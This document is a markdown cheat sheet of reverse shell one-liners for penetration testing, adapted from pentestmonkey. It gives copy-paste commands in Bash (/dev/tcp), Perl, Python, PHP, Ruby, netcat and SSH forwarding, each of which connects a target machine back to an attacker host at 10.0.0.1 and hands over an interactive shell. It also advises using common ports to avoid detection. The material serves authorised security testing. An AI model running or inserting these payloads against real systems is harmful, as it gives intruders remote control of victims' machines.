# Reverse shell

Starting list sourced from: http://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet

When doing any reverse shell, like all other "suspicious" activities, these needs to be as less than suspicious as possible. For this, on your target machine, your reverse shell connection should go out on a common well know port. For instance, if your target machine spawn out a connection on port `1234` will be very fast caught.

If you’re lucky enough to find a command execution vulnerability during a penetration test, pretty soon afterwards you’ll probably want an interactive shell.

If it’s not possible to add a new account / SSH key / .rhosts file and just log in, your next step is likely to be either trowing back a reverse shell or binding a shell to a TCP port.  This page deals with the former.

Your options for creating a reverse shell are limited by the scripting languages installed on the target system – though you could probably upload a binary program too if you’re suitably well prepared.

The examples shown are tailored to Unix-like systems.  Some of the examples below should also work on Windows if you use substitute “/bin/sh -i” with “cmd.exe”.

Each of the methods below is aimed to be a one-liner that you can copy/paste.  As such they’re quite short lines, but not very readable.

## Bash

Some versions of [bash can send you a reverse shell](http://www.gnucitizen.org/blog/reverse-shell-with-bash/) (this was tested on Ubuntu 10.10):

    bash -i >& /dev/tcp/10.0.0.1/8080 0>&1

No `/dev/tcp` on older Debians, but use nc, socat, TCL, awk or any interpreter like Python, and so on.).

## Perl

```commandline
perl -e 'use Socket; $i="10.0.0.1"; $p=1234; socket(S,PF_INET, SOCK_STREAM, getprotobyname("tcp")); if(connect(S,sockaddr_in($p,inet_aton($i)))){ open(STDIN,">&S"); open(STDOUT,">&S"); open(STDERR,">&S"); exec("/bin/sh -i");};'
```

See: http://pentestmonkey.net/tools/web-shells/perl-reverse-shell

## Python

```commandline
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```


## PHP

```commandline
php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'
```

## Ruby

```commandline
ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i; exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```

Note need -l on some versions, and many does NOT support -e anymore

## SSH

```commandline
ssh -NR 3333:localhost:22 user@yourhost
```

## NetCat

Netcat is rarely present on production systems and even if it is there are several version of netcat, some of which don’t support the -e option.

```commandline
nc -e /bin/sh 10.0.0.1 1234
```

## See also

* [Web Reverse Shell](web-reverse-shell)
* https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md#powershell



